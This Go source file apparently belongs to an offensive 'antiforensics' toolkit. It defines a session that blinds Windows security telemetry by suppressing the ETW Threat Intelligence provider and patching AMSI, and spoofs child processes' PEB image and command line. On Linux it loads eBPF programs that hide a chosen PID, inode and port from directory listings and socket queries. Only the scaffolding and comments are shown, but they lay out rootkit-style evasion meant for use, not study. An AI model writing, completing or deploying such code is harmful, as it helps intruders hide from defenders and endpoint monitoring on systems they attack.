package antiforensics

import (
	"context"
	"os/exec"
	"sync"
)

// Config selects the platform path and the per-session parameters.
type Config struct {
	Platform string // "windows" | "linux"; empty = runtime.GOOS

	// Windows: provider id suppressed by ETW mode 3. Zero selects
	// ThreatIntelligenceProviderData1.
	ThreatIntelProvider uint32
	// Windows: when true, PatchAMSI12 is skipped.
	SkipAMSI bool
	// Windows: PEB spoofing applied to children spawned by Wrap/Run.
	SpoofImage   string
	SpoofCmdline string

	// Linux: path to the compiled libbpf loader and the directory holding
	// getdents64.bpf.o / sock_diag.bpf.o.
	LoaderPath   string
	LoaderObjDir string
	// Linux: decimal PID of the worker child to hide from getdents64. This
	// must be the child process's PID, not the loader's PID: the loader
	// itself is only the process holding the links alive.
	HidePID   int
	HideInode uint32
	HideDPort uint16
}

// RunOptions are per-command overrides for Session.Run.
type RunOptions struct {
	Dir          string
	Env          []string
	SpoofImage   string
	SpoofCmdline string
}

// Session owns the resources created by Deploy and reverses them in LIFO
// order from Close.
type Session struct {
	Platform string
	Applied  []Result

	mu      sync.Mutex
	handles []func() Result
	cfg     Config

	// Linux loader state. loaderPID is the process that owns the eBPF links;
	// it is not the process being hidden (see Config.HidePID).
	loader    *exec.Cmd
	loaderPID int
	loaderFD  uintptr
}

// Deploy applies the platform's antiforensic layers and returns a ready
// session. On error, any partially applied layers are rolled back before
// returning.
func Deploy(cfg Config) (*Session, error) {
	if cfg.Platform == "" {
		switch {
		case IsWindows():
			cfg.Platform = "windows"
		case IsLinux():
			cfg.Platform = "linux"
		}
	}
	s := &Session{Platform: cfg.Platform, cfg: cfg}
	if err := s.deploy(); err != nil {
		s.Close()
		return nil, err
	}
	return s, nil
}

func (s *Session) record(r Result) {
	s.mu.Lock()
	s.Applied = append(s.Applied, r)
	s.mu.Unlock()
}

func (s *Session) addCleanup(f func() Result) {
	s.mu.Lock()
	s.handles = append(s.handles, f)
	s.mu.Unlock()
}

// Wrap runs exe with args through the session using the platform's disguised
// execution path. On Windows this is CreateProcessW(CREATE_SUSPENDED) with
// the child's PEB rewritten before ResumeThread; ETW mode 3 is re-armed first.
func (s *Session) Wrap(exe string, args []string) (stdout, stderr []byte, code int, err error) {
	return s.Run(context.Background(), exe, args, RunOptions{
		SpoofImage:   s.cfg.SpoofImage,
		SpoofCmdline: s.cfg.SpoofCmdline,
	})
}

// Run is Wrap with a context and per-command options.
func (s *Session) Run(ctx context.Context, exe string, args []string, opts RunOptions) (stdout, stderr []byte, code int, err error) {
	return s.run(ctx, exe, args, opts)
}

// Close executes cleanup hooks in reverse order and clears the session.
// It is idempotent.
func (s *Session) Close() []Result {
	s.mu.Lock()
	handles := s.handles
	s.handles = nil
	s.mu.Unlock()
	results := make([]Result, 0, len(handles))
	for i := len(handles) - 1; i >= 0; i-- {
		results = append(results, handles[i]())
	}
	s.mu.Lock()
	s.Applied = nil
	s.mu.Unlock()
	return results
}
